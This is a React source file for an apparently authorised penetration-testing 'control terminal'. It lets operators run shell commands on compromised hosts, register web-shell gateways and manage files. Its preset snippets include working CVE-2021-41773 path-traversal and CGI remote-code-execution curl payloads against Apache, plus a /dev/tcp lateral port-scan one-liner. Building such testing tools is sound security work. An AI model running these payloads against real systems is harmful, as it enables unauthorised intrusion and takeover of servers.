import {
  useCallback,
  useEffect,
  useId,
  useMemo,
  useRef,
  useState,
  type FormEvent,
  type KeyboardEvent,
} from "react";
import {
  api,
  type ConsoleExecResult,
  type ControlHost,
  type ProjectDetail,
  type SessionRecord,
} from "../api";
import { sessionPermissionMode } from "../labels";
import { ControlFileManager } from "./ControlFileManager";
import { Modal } from "./Modal";
import { Icon, errorMessage, formatClock } from "./ui";

export interface ConsoleHostTarget {
  nodeId?: string;
  label: string;
  targetUrl?: string;
}

export interface ControlTerminalProps {
  open: boolean;
  session: SessionRecord;
  project?: ProjectDetail | null;
  /** Set when opened from a bubble-graph host node. */
  initialHost?: ConsoleHostTarget | null;
  onClose: () => void;
  onExecuted?: (result: ConsoleExecResult) => void;
}

type ControlTab = "terminal" | "files";

interface TerminalEntry {
  id: string;
  command: string;
  time: string;
  prompt: string;
  pending: boolean;
  result?: ConsoleExecResult;
  error?: string;
}

interface ConsoleSnippet {
  id: string;
  alias: string;
  label: string;
  hint: string;
  command: string;
  keywords: string[];
  featured?: boolean;
}

const SNIPPETS: ConsoleSnippet[] = [
  {
    id: "fingerprint",
    alias: "fp",
    label: "目标指纹",
    hint: "请求首页并查看响应头",
    command: "curl -sS -i --max-time 10 '{TARGET}/' | head -n 12",
    keywords: ["finger", "指纹", "target", "title", "首页", "响应头"],
    featured: true,
  },
  {
    id: "robots",
    alias: "robots",
    label: "robots.txt",
    hint: "查看站点声明的抓取范围",
    command: "curl -sS -i --max-time 10 '{TARGET}/robots.txt' | head -n 20",
    keywords: ["robot", "爬虫", "抓取"],
    featured: true,
  },
  {
    id: "cve-2021-41773-read",
    alias: "cve-read",
    label: "CVE-2021-41773 · 路径穿越",
    hint: "Apache 2.4.49 文件读取验证",
    command:
      "curl --path-as-is -sS -i --max-time 10 --request-target '/icons/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd' '{TARGET}/' | head -n 15",
    keywords: ["cve", "41773", "traversal", "passwd", "穿越", "读取"],
    featured: true,
  },
  {
    id: "cve-2021-41773-rce",
    alias: "cve-rce",
    label: "CVE-2021-41773 · CGI 命令执行",
    hint: "向 /bin/sh 发送一条只读命令",
    command:
      "curl --path-as-is -sS --max-time 15 -X POST --request-target '/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/bin/sh' '{TARGET}/' --data-binary 'echo Content-Type: text/plain; echo; id; hostname'",
    keywords: ["cve", "41773", "rce", "cgi", "执行", "shell"],
    featured: true,
  },
  {
    id: "lateral-probe",
    alias: "lateral",
    label: "横移 · 内网端口探活",
    hint: "从当前受控主机探测另一授权目标",
    command:
      "/bin/bash -c 'for p in 22 80 443 8080 8081 3306 6379; do (exec 3<>/dev/tcp/{HOST}/$p) 2>/dev/null && echo \"open: $p\"; done; echo probe-done'",
    keywords: ["pivot", "横移", "端口", "probe", "内网", "lateral"],
    featured: true,
  },
  {
    id: "whoami",
    alias: "whoami",
    label: "身份与主机",
    hint: "一次查看当前用户、主机名、内核与目录",
    command: "id; whoami; hostname; uname -sr; pwd",
    keywords: ["身份", "主机", "id", "uname", "info"],
  },
  {
    id: "ports",
    alias: "ports",
    label: "本机监听端口",
    hint: "查看当前主机的监听端口",
    command:
      "ss -lntp 2>/dev/null || netstat -lntp 2>/dev/null || cat /proc/net/tcp",
    keywords: ["端口", "listen", "ss", "netstat", "socket"],
  },
  {
    id: "procs",
    alias: "procs",
    label: "进程速览",
    hint: "查看当前运行进程（前 25 行）",
    command: "ps auxww 2>/dev/null | head -n 25",
    keywords: ["process", "进程", "ps", "task"],
  },
  {
    id: "files",
    alias: "files",
    label: "目录清单",
    hint: "查看当前目录与文件详情",
    command: "pwd; ls -la",
    keywords: ["目录", "文件", "ls", "list", "dir"],
  },
];

const PRESETS = SNIPPETS.filter((snippet) => snippet.featured);
const SHELL_COMMANDS = [
  "base64",
  "cat",
  "chmod",
  "cp",
  "curl",
  "echo",
  "find",
  "grep",
  "head",
  "hostname",
  "id",
  "ls",
  "mkdir",
  "printf",
  "ps",
  "pwd",
  "rm",
  "ss",
  "tail",
  "uname",
  "wget",
  "whoami",
];

interface CompletionItem {
  key: string;
  alias: string;
  label: string;
  hint: string;
  value: string;
  kind: "snippet" | "command";
}

interface CompletionCycle {
  items: CompletionItem[];
  index: number;
  current: string;
}

function snippetCommand(snippet: ConsoleSnippet, attackTarget: string): string {
  let targetHost = "";
  try {
    targetHost = new URL(
      /^https?:\/\//.test(attackTarget) ? attackTarget : `http://${attackTarget}`,
    ).hostname;
  } catch {
    targetHost = attackTarget.replace(/^https?:\/\//, "").split("/")[0].split(":")[0];
  }
  return snippet.command
    .replaceAll("{TARGET}", stripTrailingSlash(attackTarget))
    .replaceAll("{HOST}", targetHost);
}

function completionItemsFor(draft: string, attackTarget: string): CompletionItem[] {
  const text = draft.trim();
  if (!text) {
    return SNIPPETS.map((snippet) => ({
      key: `snippet:${snippet.id}`,
      alias: snippet.alias,
      label: snippet.label,
      hint: snippet.hint,
      value: snippetCommand(snippet, attackTarget),
      kind: "snippet",
    }));
  }
  if (!/^[A-Za-z0-9_.:-]+$/.test(text)) return [];
  const lower = text.toLowerCase();
  let matched = SNIPPETS.filter((snippet) =>
    snippet.alias.toLowerCase().startsWith(lower),
  );
  if (matched.length === 0) {
    matched = SNIPPETS.filter(
      (snippet) =>
        snippet.keywords.some((keyword) => keyword.toLowerCase().startsWith(lower)) ||
        snippet.label.toLowerCase().includes(lower),
    );
  }
  if (matched.length > 0) {
    return matched.map((snippet) => ({
      key: `snippet:${snippet.id}`,
      alias: snippet.alias,
      label: snippet.label,
      hint: snippet.hint,
      value: snippetCommand(snippet, attackTarget),
      kind: "snippet",
    }));
  }
  return SHELL_COMMANDS.filter((command) => command.startsWith(lower)).map(
    (command) => ({
      key: `command:${command}`,
      alias: command,
      label: "系统命令",
      hint: `补全命令 ${command}`,
      value: `${command} `,
      kind: "command",
    }),
  );
}

function entryId(): string {
  try {
    if (typeof crypto !== "undefined" && "randomUUID" in crypto) {
      return crypto.randomUUID();
    }
  } catch {
    /* fall through */
  }
  return `cmd-${Date.now()}-${Math.random().toString(16).slice(2)}`;
}

function stripTrailingSlash(value: string | undefined | null): string {
  return (value ?? "").trim().replace(/\/+$/, "");
}

function defaultTargetFor(
  session: SessionRecord,
  project: ProjectDetail | null | undefined,
  initialHost: ConsoleHostTarget | null | undefined,
): string {
  const sessionTarget = stripTrailingSlash(session.target || project?.target_url);
  if (!initialHost) return sessionTarget || "http://host.docker.internal:9999";
  if (initialHost.targetUrl) return stripTrailingSlash(initialHost.targetUrl);
  const label = initialHost.label.trim();
  if (sessionTarget) {
    try {
      const parsed = new URL(sessionTarget);
      if (label && (parsed.hostname === label || parsed.host === label)) {
        return sessionTarget;
      }
    } catch {
      /* ignore malformed target */
    }
  }
  if (/^https?:\/\//.test(label)) return stripTrailingSlash(label);
  return label ? `http://${label}` : sessionTarget;
}

function hostHostname(host: ControlHost): string {
  return (host.address || "").split(":")[0].toLowerCase();
}

export function ControlTerminal({
  open,
  session,
  project,
  initialHost,
  onClose,
  onExecuted,
}: ControlTerminalProps) {
  const terminalInputId = useId();
  const completionListId = useId();
  const inputRef = useRef<HTMLInputElement>(null);
  const endRef = useRef<HTMLDivElement>(null);
  const [hosts, setHosts] = useState<ControlHost[]>([]);
  const [hostsLoading, setHostsLoading] = useState(false);
  const [hostsError, setHostsError] = useState("");
  const [selectedHostId, setSelectedHostId] = useState("attacker");
  const [activeTab, setActiveTab] = useState<ControlTab>("terminal");
  const [attackTarget, setAttackTarget] = useState(
    defaultTargetFor(session, project, initialHost),
  );
  const [entriesByHost, setEntriesByHost] = useState<Record<string, TerminalEntry[]>>({});
  const [historyByHost, setHistoryByHost] = useState<Record<string, string[]>>({});
  const [draft, setDraft] = useState("");
  const [historyCursor, setHistoryCursor] = useState<number | null>(null);
  const [historyDraft, setHistoryDraft] = useState("");
  const [completion, setCompletion] = useState<CompletionCycle | null>(null);
  const [busy, setBusy] = useState(false);
  const [notice, setNotice] = useState("");
  const [enrollOpen, setEnrollOpen] = useState(false);
  const [enrollName, setEnrollName] = useState("");
  const [enrollUrl, setEnrollUrl] = useState("");
  const [enrollTarget, setEnrollTarget] = useState("");
  const [enrollRoot, setEnrollRoot] = useState("/");
  const [enrollBusy, setEnrollBusy] = useState(false);
  const [enrollError, setEnrollError] = useState("");

  const permissionMode = sessionPermissionMode(session);
  const eligible = permissionMode === "full" && session.mode === "live";
  const currentHost = useMemo(
    () => hosts.find((item) => item.id === selectedHostId) ?? hosts[0] ?? null,
    [hosts, selectedHostId],
  );
  const entries = entriesByHost[selectedHostId] ?? [];
  const promptText = currentHost
    ? `operator@${currentHost.kind === "attacker" ? "attacker" : hostHostname(currentHost) || "host"}:${
        currentHost.kind === "attacker" ? "~" : currentHost.root === "/" ? "/" : currentHost.root
      }$`
    : "operator@attacker:~$";
  const completionActive = completion !== null && draft === completion.current;
  const suggestions =
    completion !== null && draft === completion.current
      ? completion.items
      : completionItemsFor(draft, attackTarget);
  const activeCompletionIndex =
    completion !== null && draft === completion.current ? completion.index : -1;

  const refreshHosts = useCallback(
    async (preferNodeId?: string | null, preferredId?: string | null) => {
      setHostsLoading(true);
      setHostsError("");
      try {
        const response = await api.listControlHosts(session.id);
        const list = response.hosts ?? [];
        setHosts(list);
        setSelectedHostId((previous) => {
          const preferred = preferredId
            ? list.find((item) => item.id === preferredId)
            : null;
          const byNode = preferNodeId
            ? list.find((item) => item.node_id && item.node_id === preferNodeId)
            : null;
          const existing = list.find((item) => item.id === previous && item.kind !== "attacker");
          return (preferred ?? byNode ?? existing ?? list[0])?.id ?? "attacker";
        });
      } catch (reason) {
        setHostsError(errorMessage(reason, "读取受控主机列表失败"));
        setHosts([]);
      } finally {
        setHostsLoading(false);
      }
    },
    [session.id],
  );

  /* Refresh host registry and resolve the graph-node target each time the
     terminal is opened for a session / initialHost. */
  const initialNodeId = initialHost?.nodeId ?? null;
  const initialLabel = initialHost?.label ?? null;
  const initialTargetUrl = initialHost?.targetUrl ?? null;
  useEffect(() => {
    if (!open) return;
    setAttackTarget(defaultTargetFor(session, project, initialHost));
    setActiveTab("terminal");
    setEnrollOpen(false);
    setEnrollError("");
    setEnrollBusy(false);
    setNotice("");
    setDraft("");
    setCompletion(null);
    setHistoryCursor(null);
    setBusy(false);
    void refreshHosts(initialNodeId, null);
    // initialHost fields are captured through the primitives above.
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [open, session.id, initialNodeId, initialLabel, initialTargetUrl]);

  useEffect(() => {
    setDraft("");
    setCompletion(null);
    setHistoryCursor(null);
    setHistoryDraft("");
    setEnrollOpen(false);
    setEnrollError("");
  }, [selectedHostId]);

  useEffect(() => {
    if (!open) return;
    endRef.current?.scrollIntoView({ block: "nearest" });
  }, [entries, busy, open, activeTab, selectedHostId]);

  useEffect(() => {
    if (open && eligible && activeTab === "terminal") {
      const timer = window.setTimeout(() => inputRef.current?.focus(), 80);
      return () => window.clearTimeout(timer);
    }
  }, [open, eligible, activeTab, selectedHostId]);

  const unresolvedHostNotice =
    initialHost && currentHost?.kind === "attacker" && !hostsLoading
      ? `主机「${initialHost.label}」尚未登记受控终端。当前命令仍从攻击机执行，目标已填入上方；取得并部署网关后，点击「接入受控主机」登记即可进入它的 Shell 与文件管理。`
      : "";

  const execute = async () => {
    const command = draft.trim();
    if (!command || busy || !eligible || !currentHost) return;
    const hostId = currentHost.id;
    const id = entryId();
    const entry: TerminalEntry = {
      id,
      command,
      time: formatClock(new Date()),
      prompt: promptText,
      pending: true,
    };
    setEntriesByHost((previous) => ({
      ...previous,
      [hostId]: [...(previous[hostId] ?? []), entry],
    }));
    setHistoryByHost((previous) => {
      const current = previous[hostId] ?? [];
      const next = current[current.length - 1] === command ? current : [...current, command];
      return { ...previous, [hostId]: next.slice(-100) };
    });
    setHistoryCursor(null);
    setHistoryDraft("");
    setDraft("");
    setCompletion(null);
    setBusy(true);
    setNotice("");
    try {
      const result = await api.consoleExec(session.id, {
        command,
        timeout_s: 30,
        host_id: hostId,
      });
      setEntriesByHost((previous) => ({
        ...previous,
        [hostId]: (previous[hostId] ?? []).map((item) =>
          item.id === id ? { ...item, pending: false, result } : item,
        ),
      }));
      if (result.host && result.host.id === hostId) {
        setHosts((previous) =>
          previous.map((item) =>
            item.id === hostId
              ? { ...item, status: result.ok ? "ready" : "error", last_error: result.ok ? "" : result.error ?? "" }
              : item,
          ),
        );
      }
      onExecuted?.(result);
    } catch (reason) {
      const message = errorMessage(reason, "命令执行失败");
      setEntriesByHost((previous) => ({
        ...previous,
        [hostId]: (previous[hostId] ?? []).map((item) =>
          item.id === id ? { ...item, pending: false, error: message } : item,
        ),
      }));
      setDraft((current) => current || command);
    } finally {
      setBusy(false);
      window.requestAnimationFrame(() => inputRef.current?.focus());
    }
  };

  const handleTerminalKeyDown = (event: KeyboardEvent<HTMLInputElement>) => {
    if ((event.ctrlKey || event.metaKey) && event.key.toLowerCase() === "l") {
      event.preventDefault();
      if (!busy) {
        setEntriesByHost((previous) => ({ ...previous, [selectedHostId]: [] }));
      }
      return;
    }
    if ((event.ctrlKey || event.metaKey) && event.key.toLowerCase() === "c") {
      event.preventDefault();
      if (!busy && draft) {
        setDraft("");
        setCompletion(null);
        setHistoryCursor(null);
      }
      return;
    }
    if (event.key === "Escape" && completionActive) {
      event.preventDefault();
      event.stopPropagation();
      setCompletion(null);
      return;
    }
    if (
      event.key === "Tab" &&
      !event.ctrlKey &&
      !event.metaKey &&
      !event.altKey
    ) {
      if (busy) return;
      const items =
        completion !== null && draft === completion.current
          ? completion.items
          : completionItemsFor(draft, attackTarget);
      if (items.length === 0) {
        setCompletion(null);
        return;
      }
      event.preventDefault();
      const nextIndex =
        completion !== null && draft === completion.current
          ? (completion.index + (event.shiftKey ? -1 : 1) + items.length) % items.length
          : event.shiftKey
            ? items.length - 1
            : 0;
      const selected = items[nextIndex];
      setDraft(selected.value);
      setCompletion({
        items,
        index: nextIndex,
        current: selected.value,
      });
      setHistoryCursor(null);
      return;
    }
    if (event.key === "Enter") {
      event.preventDefault();
      if (!event.nativeEvent.isComposing) void execute();
      return;
    }
    if (event.key === "ArrowUp" || event.key === "ArrowDown") {
      const history = historyByHost[selectedHostId] ?? [];
      if (history.length === 0 || busy) return;
      event.preventDefault();
      setCompletion(null);
      if (event.key === "ArrowUp") {
        const nextCursor =
          historyCursor === null ? history.length - 1 : Math.max(0, historyCursor - 1);
        if (historyCursor === null) setHistoryDraft(draft);
        setHistoryCursor(nextCursor);
        setDraft(history[nextCursor] ?? "");
      } else if (historyCursor !== null) {
        if (historyCursor >= history.length - 1) {
          setHistoryCursor(null);
          setDraft(historyDraft);
        } else {
          const nextCursor = historyCursor + 1;
          setHistoryCursor(nextCursor);
          setDraft(history[nextCursor] ?? "");
        }
      }
    }
  };

  const openEnroll = () => {
    let label =
      initialHost?.label ||
      (currentHost?.kind === "remote" ? currentHost.address : "") ||
      "";
    if (!label) {
      try {
        label = new URL(
          attackTarget.startsWith("http") ? attackTarget : `http://${attackTarget || "127.0.0.1"}`,
        ).hostname;
      } catch {
        label = "受控主机";
      }
    }
    setEnrollName(currentHost?.kind === "remote" ? `${currentHost.name}（副本）` : label || "受控主机");
    setEnrollUrl(attackTarget ? (/^https?:\/\//.test(attackTarget) ? `${stripTrailingSlash(attackTarget)}/` : `http://${attackTarget}/`) : "");
    setEnrollTarget("");
    setEnrollRoot("/");
    setEnrollError("");
    setEnrollOpen(true);
  };

  const submitEnroll = async (event: FormEvent) => {
    event.preventDefault();
    if (enrollBusy) return;
    if (!enrollName.trim() || !enrollUrl.trim() || !enrollTarget.trim()) {
      setEnrollError("请填写名称、基础 URL 与请求目标");
      return;
    }
    setEnrollBusy(true);
    setEnrollError("");
    try {
      const response = await api.registerControlHost(session.id, {
        name: enrollName.trim(),
        url: enrollUrl.trim(),
        request_target: enrollTarget.trim(),
        root: enrollRoot.trim() || "/",
        node_id: initialHost?.nodeId || undefined,
      });
      setHosts(response.hosts ?? []);
      setSelectedHostId(response.host.id);
      setEnrollOpen(false);
      setActiveTab("terminal");
      setNotice(`已接入受控主机「${response.host.name}」，控制终端已切换到 ${response.host.address}`);
      window.setTimeout(() => inputRef.current?.focus(), 80);
    } catch (reason) {
      setEnrollError(errorMessage(reason, "登记受控主机失败"));
    } finally {
      setEnrollBusy(false);
    }
  };

  const removeCurrentRemote = async () => {
    if (!currentHost || currentHost.kind === "attacker" || busy) return;
    if (!window.confirm(`从受控主机列表移除「${currentHost.name}」？（不会卸载目标上的网关文件）`)) return;
    try {
      await api.deleteControlHost(session.id, currentHost.id);
      setNotice(`已移除受控主机「${currentHost.name}」`);
      await refreshHosts(null, "attacker");
    } catch (reason) {
      setHostsError(errorMessage(reason, "移除受控主机失败"));
    }
  };

  const fillPreset = (preset: ConsoleSnippet) => {
    if (busy || !eligible) return;
    setDraft(snippetCommand(preset, attackTarget));
    setCompletion(null);
    setHistoryCursor(null);
    window.requestAnimationFrame(() => inputRef.current?.focus());
  };

  const applyCompletion = (item: CompletionItem) => {
    if (busy || !eligible) return;
    setDraft(item.value);
    setCompletion(null);
    setHistoryCursor(null);
    window.requestAnimationFrame(() => inputRef.current?.focus());
  };

  const controlledCount = Math.max(0, hosts.length - 1);
  const activeHostStatus =
    currentHost?.kind === "attacker"
      ? "online"
      : currentHost?.status === "ready"
        ? "在线"
        : currentHost?.status === "error"
          ? "异常"
          : "已登记";

  return (
    <Modal
      open={open}
      title="控制终端"
      subtitle="选择受控主机 · 人工签发 Shell · 文件管理与传输"
      onClose={onClose}
      size="lg"
      className="control-modal"
      footer={
        <>
          <span className="console-foot__note">
            主机终端与文件操作只对已登记的受控主机开放；Shell 命令以 <code>operator → run_shell</code> 写入时间线与报告。
          </span>
          <button type="button" className="btn btn--sm" onClick={onClose}>
            关闭
          </button>
        </>
      }
    >
      <div className="control-shell">
        <div className="ctl-context" aria-label="受控主机与目标">
          <label className="ctl-hostpick">
            <span>主机</span>
            <select
              value={selectedHostId}
              onChange={(event) => {
                setNotice("");
                setSelectedHostId(event.target.value);
              }}
              disabled={busy || hostsLoading}
              aria-label="选择控制主机"
            >
              {hosts.length === 0 ? <option value="attacker">攻击机 · mini-attacker</option> : null}
              {hosts.map((host) => (
                <option key={host.id} value={host.id}>
                  {host.kind === "attacker" ? "攻击机 · mini-attacker" : `受控 · ${host.name} · ${host.address}`}
                </option>
              ))}
            </select>
            {controlledCount > 0 ? <em>{controlledCount} 台受控</em> : null}
          </label>
          <label className="ctl-targetpick">
            <Icon name="target" size={15} aria-hidden="true" />
            <span className="sr-only">攻击目标（剧本变量）</span>
            <input
              value={attackTarget}
              onChange={(event) => {
                setAttackTarget(event.target.value);
                setCompletion(null);
              }}
              placeholder="http://目标主机:端口"
              spellCheck={false}
              autoComplete="off"
              aria-label="攻击目标（剧本变量）"
              disabled={busy}
            />
          </label>
          <button
            type="button"
            className="btn btn--ghost btn--sm ctl-enroll-toggle"
            onClick={() => (enrollOpen ? setEnrollOpen(false) : openEnroll())}
            disabled={!eligible || busy || hostsLoading}
            aria-expanded={enrollOpen}
          >
            <Icon name="plus" size={15} />
            接入受控主机
          </button>
          {currentHost?.kind === "remote" ? (
            <button
              type="button"
              className="btn btn--ghost btn--sm ctl-remove-host"
              onClick={() => void removeCurrentRemote()}
              disabled={busy}
              title="从列表移除该受控主机（不卸载目标文件）"
            >
              移除
            </button>
          ) : null}
        </div>

        {!eligible ? (
          <div className="console-locked" role="status">
            <Icon name="shield" size={18} />
            <div>
              <strong>控制终端仅在完全权限的实时会话中开放</strong>
              <p>
                {permissionMode === "qa"
                  ? "仅问答会话为只读模式。"
                  : session.mode !== "live"
                    ? "模拟会话只用于界面冒烟。"
                    : "请先在会话头部的「权限范围」中切换到完全权限。"}
              </p>
            </div>
          </div>
        ) : null}

        {hostsError ? (
          <div className="ctl-notice ctl-notice--error" role="alert">
            <span>{hostsError}</span>
            <button type="button" className="btn btn--ghost btn--sm" onClick={() => void refreshHosts(initialNodeId, null)}>
              重试
            </button>
          </div>
        ) : null}
        {unresolvedHostNotice ? (
          <div className="ctl-notice" role="status">
            <Icon name="info" size={16} aria-hidden="true" />
            <span>{unresolvedHostNotice}</span>
          </div>
        ) : null}
        {notice ? (
          <div className="ctl-notice ctl-notice--ok" role="status">
            <Icon name="check" size={16} aria-hidden="true" />
            <span>{notice}</span>
          </div>
        ) : null}

        {enrollOpen ? (
          <form className="ctl-enroll" onSubmit={(event) => void submitEnroll(event)}>
            <div className="ctl-enroll__head">
              <div>
                <strong>接入受控主机</strong>
                <span>登记一个已在目标上部署好的 HTTP Shell 网关（WebShell / CGI 网关）。</span>
              </div>
              <button
                type="button"
                className="icon-btn icon-btn--sm"
                onClick={() => setEnrollOpen(false)}
                aria-label="收起到接入表单"
              >
                <Icon name="close" size={16} />
              </button>
            </div>
            <div className="ctl-enroll__grid">
              <label>
                <span>显示名称</span>
                <input value={enrollName} onChange={(event) => setEnrollName(event.target.value)} placeholder="例如 192.168.132.11 · Web 网关" disabled={enrollBusy} autoFocus />
              </label>
              <label>
                <span>基础 URL</span>
                <input value={enrollUrl} onChange={(event) => setEnrollUrl(event.target.value)} placeholder="http://192.168.132.11:8081/" disabled={enrollBusy} spellCheck={false} />
              </label>
              <label className="ctl-enroll__wide">
                <span>请求目标 request_target（网关原始路径）</span>
                <input value={enrollTarget} onChange={(event) => setEnrollTarget(event.target.value)} placeholder="/cgi-bin/…/tmp/.hc/gate.sh 或 /shell.php" disabled={enrollBusy} spellCheck={false} autoComplete="off" />
              </label>
              <label>
                <span>文件根目录</span>
                <input value={enrollRoot} onChange={(event) => setEnrollRoot(event.target.value)} placeholder="/" disabled={enrollBusy} spellCheck={false} />
              </label>
              <div className="ctl-enroll__actions">
                <button type="submit" className="btn btn--primary btn--sm" disabled={enrollBusy}>
                  {enrollBusy ? "正在验证并登记…" : "登记并连接"}
                </button>
                <button type="button" className="btn btn--ghost btn--sm" onClick={() => setEnrollOpen(false)} disabled={enrollBusy}>
                  取消
                </button>
              </div>
            </div>
            {enrollError ? (
              <div className="ctl-enroll__error" role="alert">
                {enrollError}
              </div>
            ) : null}
            <p className="ctl-enroll__hint">
              URL 必须位于当前会话 scope 内。登记不会上传或安装网关，只保存连接信息；首次 Shell 调用即可验证网关是否可用与权限是否足够。
            </p>
          </form>
        ) : null}

        {eligible ? (
          <>
            <div className="ctl-tabs" role="tablist" aria-label="控制终端功能">
              <button
                type="button"
                role="tab"
                id="ctl-tab-terminal"
                aria-selected={activeTab === "terminal"}
                aria-controls="ctl-panel-terminal"
                className={`ctl-tab${activeTab === "terminal" ? " is-active" : ""}`}
                onClick={() => setActiveTab("terminal")}
              >
                <Icon name="terminal" size={16} />
                终端 Shell
                <span>{entries.length > 0 ? entries.length : ""}</span>
              </button>
              <button
                type="button"
                role="tab"
                id="ctl-tab-files"
                aria-selected={activeTab === "files"}
                aria-controls="ctl-panel-files"
                className={`ctl-tab${activeTab === "files" ? " is-active" : ""}`}
                onClick={() => setActiveTab("files")}
                disabled={!currentHost || hostsLoading}
              >
                <Icon name="folder" size={16} />
                文件管理
                <span>{currentHost?.kind === "attacker" ? "workspace" : "文件传输"}</span>
              </button>
              <span className="ctl-tabs__meta">
                {currentHost ? (
                  <>
                    <b className={`ctl-dot ctl-dot--${activeHostStatus === "online" || activeHostStatus === "在线" ? "on" : activeHostStatus === "异常" ? "bad" : "idle"}`} />
                    {currentHost.name} · {currentHost.transport === "container" ? "加固容器" : "HTTP Shell"} · {activeHostStatus}
                  </>
                ) : null}
              </span>
            </div>

            {activeTab === "terminal" ? (
              <div
                className="ctl-terminal"
                id="ctl-panel-terminal"
                role="tabpanel"
                aria-labelledby="ctl-tab-terminal"
              >
                <div className="ctl-presets" role="group" aria-label="快捷剧本">
                  <span className="ctl-presets__label">快捷剧本</span>
                  {PRESETS.map((preset) => (
                    <button
                      key={preset.id}
                      type="button"
                      className="ctl-preset"
                      onClick={() => fillPreset(preset)}
                      title={`${preset.hint} · 填入后可修改`}
                      disabled={busy || !eligible}
                    >
                      {preset.label}
                    </button>
                  ))}
                </div>
                <div className="ctl-term__bar">
                  <span className="ctl-term__dots" aria-hidden="true"><i /><i /><i /></span>
                  <span className="ctl-term__title">
                    bash — {currentHost?.kind === "attacker" ? "mini-attacker" : currentHost?.address || "host"} — Mini Cochise Control Terminal
                  </span>
                  <span className="ctl-term__badge">{currentHost?.transport === "http_shell" ? "HTTP SHELL" : "CONTAINER"}</span>
                </div>
                <div
                  className="ctl-term__screen"
                  role="log"
                  aria-live="polite"
                  aria-label="终端输出"
                  onClick={() => inputRef.current?.focus()}
                >
                  <div className="ctl-term__banner">
            <span>Mini Cochise Control Terminal 0.6.4</span>
                    <span>host={currentHost?.name || "—"} · root={currentHost?.root || "/"} · scope 校验开启</span>
                    <span className="ctl-term__banner-dim">↑↓ 历史命令 · Tab 补全快捷指令 · Ctrl+L 清屏 · Ctrl+C 清除当前输入</span>
                  </div>

                  {entries.map((entry) => {
                    const result = entry.result;
                    const failed = Boolean(entry.error) || (result ? !result.ok || (result.exit_code !== null && result.exit_code !== 0) : false);
                    return (
                      <div className="ctl-term__entry" key={entry.id}>
                        <div className="ctl-term__cmdline">
                          <span className="ctl-term__prompt">{entry.prompt}</span>
                          <span className="ctl-term__cmd">{entry.command}</span>
                        </div>
                        {entry.pending ? (
                          <div className="ctl-term__pending">
                            <span className="spinner console-spinner" aria-hidden="true" /> 执行中…
                          </div>
                        ) : result ? (
                          <>
                            {result.stdout ? <pre className="ctl-term__stdout">{result.stdout}</pre> : null}
                            {result.stderr ? <pre className="ctl-term__stderr">{result.stderr}</pre> : null}
                            {result.error && !result.stderr ? (
                              <div className="ctl-term__error">{result.error}</div>
                            ) : null}
                            {!result.stdout && !result.stderr && !result.error ? (
                              <div className="ctl-term__emptyout">（无输出）</div>
                            ) : null}
                            <div className={`ctl-term__meta${failed ? " is-failed" : ""}`}>
                              <span>{failed ? "失败" : "成功"} · exit {result.exit_code ?? "—"} · {result.duration_ms} ms</span>
                              {result.event_ids?.call || result.event_ids?.result ? (
                                <span>evidence {result.event_ids.call ? `#${result.event_ids.call}` : ""}{result.event_ids.call && result.event_ids.result ? " → " : ""}{result.event_ids.result ? `#${result.event_ids.result}` : ""}</span>
                              ) : null}
                              {result.truncated ? <span>输出已截断</span> : null}
                              <span>{entry.time}</span>
                            </div>
                          </>
                        ) : entry.error ? (
                          <div className="ctl-term__error" role="alert">{entry.error}</div>
                        ) : null}
                      </div>
                    );
                  })}

                  <div className="ctl-term__promptline">
                    <span className="ctl-term__prompt">{promptText}</span>
                    <input
                      id={terminalInputId}
                      ref={inputRef}
                      value={draft}
                      onChange={(event) => {
                        setDraft(event.target.value);
                        setCompletion(null);
                        if (historyCursor !== null) setHistoryCursor(null);
                      }}
                      onKeyDown={handleTerminalKeyDown}
                      disabled={busy || !currentHost || hostsLoading}
                      spellCheck={false}
                      autoComplete="off"
                      autoCapitalize="off"
                      aria-label="终端命令输入"
                      aria-controls={completionListId}
                      aria-autocomplete="list"
                      placeholder={busy ? "" : "输入命令，或输入 fp / cve-rce / lateral 等别名后按 Tab 补全…"}
                    />
                    {busy ? <span className="spinner console-spinner ctl-term__busy" aria-hidden="true" /> : null}
                  </div>
                  <div ref={endRef} />
                </div>
                <div
                  className={`ctl-term__completion${completionActive ? " is-active" : ""}`}
                  id={completionListId}
                  role="group"
                  aria-label="Tab 快捷补全"
                >
                  <span className="ctl-term__completion-label">
                    <kbd>Tab</kbd>
                    补全
                  </span>
                  {suggestions.length > 0 ? (
                    <>
                      <span className="ctl-term__completion-items">
                        {suggestions.map((item, index) => (
                          <button
                            key={item.key}
                            type="button"
                            className={`ctl-complete-item${
                              index === activeCompletionIndex ? " is-active" : ""
                            }`}
                            onClick={() => applyCompletion(item)}
                            title={`${item.hint} · 点击或按 Tab 填入`}
                            disabled={busy || !eligible}
                          >
                            <code>{item.alias}</code>
                            <span>{item.label}</span>
                          </button>
                        ))}
                      </span>
                      <span className="ctl-term__completion-hint" role="status">
                        {completionActive
                          ? `已填入 ${(completion?.index ?? 0) + 1}/${completion?.items.length ?? suggestions.length} · Tab 切换 · Shift+Tab 反向 · Esc 取消`
                          : suggestions.length > 1
                            ? "按 Tab 填入首个候选项，连续按 Tab 可切换"
                            : "按 Tab 填入"}
                      </span>
                    </>
                  ) : (
                    <span className="ctl-term__completion-hint">
                      输入便捷别名或命令前缀（如 fp、cve-rce、curl）后按 Tab
                    </span>
                  )}
                </div>
                <div className="ctl-term__statusbar">
                  <span><i className="ctl-status-led" /> {currentHost?.name || "未选择主机"}</span>
                  <span>{currentHost?.transport === "http_shell" ? "gateway: HTTP Shell" : "exec: docker exec mini-attacker"}</span>
                  <span>root: {currentHost?.root || "/"}</span>
                  <span className="ctl-term__statusbar-hint">Enter 执行 · ↑↓ 历史 · Tab 补全 · Ctrl+L 清屏</span>
                </div>
              </div>
            ) : currentHost ? (
              <div id="ctl-panel-files" role="tabpanel" aria-labelledby="ctl-tab-files" className="ctl-files-panel">
                <ControlFileManager key={currentHost.id} sessionId={session.id} host={currentHost} />
              </div>
            ) : null}
          </>
        ) : null}
      </div>
    </Modal>
  );
}
